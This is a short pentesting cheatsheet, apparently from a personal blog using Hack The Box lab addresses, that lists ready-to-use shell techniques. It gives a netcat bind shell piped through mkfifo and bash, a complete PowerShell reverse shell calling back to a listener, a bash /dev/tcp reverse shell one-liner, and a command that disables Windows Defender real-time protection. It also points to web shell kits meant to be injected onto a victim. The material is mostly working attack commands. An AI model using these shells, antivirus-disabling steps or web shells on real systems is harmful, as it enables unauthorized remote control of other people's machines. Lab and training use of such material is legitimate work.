---
title: 'Shells Cheatsheet'
description: 'Bind shells, reverse shells, and web shells'
category: 'Tools'
pubDate: '2026-12-29'
---

## Bind Shells

With a bind shell, the **target** starts a listener and waits for the pentester's system (attack box) to connect.

```shell-session
Target@server:~$ nc -lvnp 7777
```

```shell-session
L3bnn@htb[/htb]$ nc -nv 10.129.41.200 7777
```

Netcat alone only passes text through the pipe it sets up — it isn't a real bind shell until the target's shell itself is piped through it:

```shell-session
Target@server:~$ rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l 10.129.41.200 7777 > /tmp/f
```

```shell-session
L3bnn@htb[/htb]$ nc -nv 10.129.41.200 7777

Target@server:~$
```

## Reverse Shells

With a reverse shell, the **attack box** runs the listener and the target initiates the connection — useful when the target can't accept inbound connections but can make outbound ones.

```shell-session
L3bnn@htb[/htb]$ sudo nc -lvnp 443

Listening on 0.0.0.0 443
```

PowerShell reverse shell (client/target side):

```powershell
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.158',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

Disable AV if needed:

```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
```

Classic Linux one-liner:

```bash
bash -c 'bash -i <& /dev/tcp/10.10.14.210/9001 0<&1'
```

Catch it with `rlwrap` for a nicer local terminal experience:

```bash
rlwrap nc -nlvp 9001
```

## Web Shells

### Laudanum — One Webshell to Rule Them All

[Laudanum](https://github.com/jbarcia/Web-Shells/tree/master/laudanum) is a repository of ready-made files to inject onto a victim and get back a reverse shell, run commands straight from the browser, and more. Modify the shell to add your own listening IP before use.

### PHP Web Shells

[wwwolf-php-webshell](https://github.com/WhiteWinterWolf/wwwolf-php-webshell) is a solid full-featured option:

![PHP web shell interface](/cheatsheets/shells-cheatsheet/php-web-shell.png)
